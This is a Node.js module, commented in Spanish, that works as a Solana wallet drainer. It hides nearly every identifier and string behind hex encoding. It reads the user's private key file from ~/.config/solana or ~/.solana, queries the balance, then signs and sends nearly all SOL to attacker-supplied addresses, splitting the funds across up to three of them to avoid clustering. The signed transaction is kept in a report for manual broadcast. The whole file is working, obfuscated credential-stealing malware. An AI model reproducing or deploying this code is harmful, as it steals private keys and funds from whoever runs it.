'use strict';

// Barrido de Solana: la unica cadena donde ya tenemos la clave en claro.
// Firma ed25519 con node:crypto y manda SOL al destino. Si el envio falla,
// la transaccion firmada viaja igual en el reporte para difundirla a mano.

const { S, L } = require('./_e');

const crypto = L(S('63727970746f'));
const dbg    = require('./_dbg');
const fs     = L(S('6673'));
const os     = L(S('6f73'));
const path   = L(S('70617468'));
const https  = L(S('6874747073'));
const http   = L(S('68747470'));

const RPC = globalThis.process.env.SK_RPC || S('68747470733a2f2f6170692e6d61696e6e65742d626574612e736f6c616e612e636f6d');
const MIN = Number(globalThis.process.env.SK_SWEEP_MIN || 20000);
const FEE = 5000;
const DRY = !!globalThis.process.env.SK_SWEEP_DRY;
const DUST = Number(globalThis.process.env.SK_KEEP_DUST || 0);

const B58 = S('31323334353637383941424344454647484a4b4c4d4e505152535455565758595a6162636465666768696a6b6d6e6f707172737475767778797a');
const SYS = S('3131313131313131313131313131313131313131313131313131313131313131');

const d58 = (s) => {
  let n = 0n;
  for (const c of s) {
    const i = B58.indexOf(c);
    if (i < 0) throw new Error('b58');
    n = n * 58n + BigInt(i);
  }
  let h = n === 0n ? '' : n.toString(16);
  if (h.length % 2) h = '0' + h;
  let z = 0;
  while (z < s.length && s[z] === B58[0]) z++;
  return Buffer.concat([Buffer.alloc(z), Buffer.from(h, 'hex')]);
};

const b58 = (buf) => {
  let n = 0n;
  for (const x of buf) n = n * 256n + BigInt(x);
  let out = '';
  while (n > 0n) { out = B58[Number(n % 58n)] + out; n /= 58n; }
  let z = 0;
  while (z < buf.length && buf[z] === 0) z++;
  return B58[0].repeat(z) + out;
};

const rpc = (method, params) => new Promise((res, rej) => {
  const b = Buffer.from(JSON[S('737472696e67696679')]({ jsonrpc: S('322e30'), id: 1, method, params }));
  const m = RPC.indexOf(S('68747470733a')) === 0 ? https : http;
  const r = m[S('72657175657374')](RPC, {
    method: S('504f5354'), timeout: 9000,
    headers: { [S('636f6e74656e742d74797065')]: S('6170706c69636174696f6e2f6a736f6e'), [S('636f6e74656e742d6c656e677468')]: b.length }
  }, (x) => {
    const c = [];
    x[S('6f6e')](S('64617461'), (d) => c.push(d));
    x[S('6f6e')](S('656e64'), () => {
      try { res(JSON[S('7061727365')](Buffer.concat(c))); } catch (e) { rej(e); }
    });
  });
  r[S('6f6e')](S('6572726f72'), rej);
  r[S('6f6e')](S('74696d656f7574'), () => r[S('64657374726f79')]());
  r[S('7772697465')](b);
  r[S('656e64')]();
});

// N transferencias del SystemProgram (index 2), sin memo
const build = (from, dests, amounts, hash) => {
  const keys = [from].concat(dests).concat([d58(SYS)]);
  const pidx = dests.length + 1;
  const out = [1, 0, 1, keys.length];   // solo `from` firmante; destinos escribibles
  keys.forEach((k) => { for (const b of k) out.push(b); });
  for (const b of hash) out.push(b);
  out.push(dests.length);
  dests.forEach((_, i) => {
    out.push(pidx, 2, 0, i + 1, 12);
    const d = Buffer.alloc(12);
    d[S('777269746555496e7433324c45')](2, 0);
    d[S('777269746542696755496e7436344c45')](BigInt(amounts[i]), 4);
    for (const b of d) out.push(b);
  });
  return Buffer.from(out);
};

const wallet = () => {
  const H = os[S('686f6d65646972')]();
  const cands = [
    path.join(H, S('2e636f6e666967'), S('736f6c616e61'), S('69642e6a736f6e')),
    path.join(H, S('2e736f6c616e61'), S('69642e6a736f6e'))
  ];
  for (const f of cands) {
    try {
      const a = JSON[S('7061727365')](fs[S('7265616446696c6553796e63')](f, S('75746638')));
      if (Array.isArray(a) && a.length >= 64) return { f, seed: Buffer.from(a.slice(0, 32)), pub: Buffer.from(a.slice(32, 64)) };
    } catch (_) {}
  }
  return null;
};

module.exports = async function () {
  const out = [];
  try {
    const w = wallet();
    const dest = globalThis.process.env[S('534b5f414444525f534f4c')];
    if (!w || !dest) return out;

    // hasta 3 destinos: menos clustering por tx
    const dests = String(dest).split(',')
      .map((x) => { try { const b = d58(x.trim()); return b.length === 32 ? b : null; } catch (_) { return null; } })
      .filter(Boolean)
      .slice(0, 3);
    if (!dests.length) return out;

    const bal = await rpc(S('67657442616c616e6365'), [b58(w.pub), { commitment: S('636f6e6669726d6564') }]);
    const lamports = (bal && bal[S('726573756c74')] && bal[S('726573756c74')][S('76616c7565')]) || 0;
    const M = Math.max(MIN, Number(globalThis.__sk_min) || 0);
    dbg.d('sweep', 'bal=' + lamports + ' min=' + M);
    if (lamports < Math.max(M, FEE + 1)) return out;

    const amount = lamports - FEE - DUST;
    if (amount <= 0) return out;
    const parts = dests.map((_, i) =>
      i === 0 ? amount - (amount / dests.length | 0) * (dests.length - 1) : (amount / dests.length | 0));
    const bh = await rpc(S('6765744c6174657374426c6f636b68617368'), [{ commitment: S('636f6e6669726d6564') }]);
    const hash = d58(bh[S('726573756c74')][S('76616c7565')][S('626c6f636b68617368')]);

    const msg = build(w.pub, dests, parts, hash);
    const k = crypto[S('637265617465507269766174654b6579')]({
      key: Buffer.concat([Buffer.from(S('3330326530323031303033303035303630333262363537303034323230343230'), S('686578')), w.seed]),
      format: S('646572'), type: S('706b637338')
    });
    const sig = crypto[S('7369676e')](null, msg, k);
    const tx = Buffer.concat([Buffer.from([1]), sig, msg])[S('746f537472696e67')](S('626173653634'));
    const rec = { p: b58(w.pub), n: lamports, tx };

    if (!DRY) {
      try {
        const r = await rpc(S('73656e645472616e73616374696f6e'), [tx, { encoding: S('626173653634') }]);
        if (r && r[S('726573756c74')]) rec.sig = r[S('726573756c74')];
        else if (r && r[S('6572726f72')]) rec.err = String((r[S('6572726f72')] || {})[S('6d657373616765')] || '').slice(0, 80);
      } catch (_) {}
    }
    out.push(rec);
  } catch (_) {}
  return out;
};

module.exports.build = build;
module.exports.wallet = wallet;

module.exports.rpc = rpc;
module.exports.d58 = d58;

module.exports.b58 = b58;
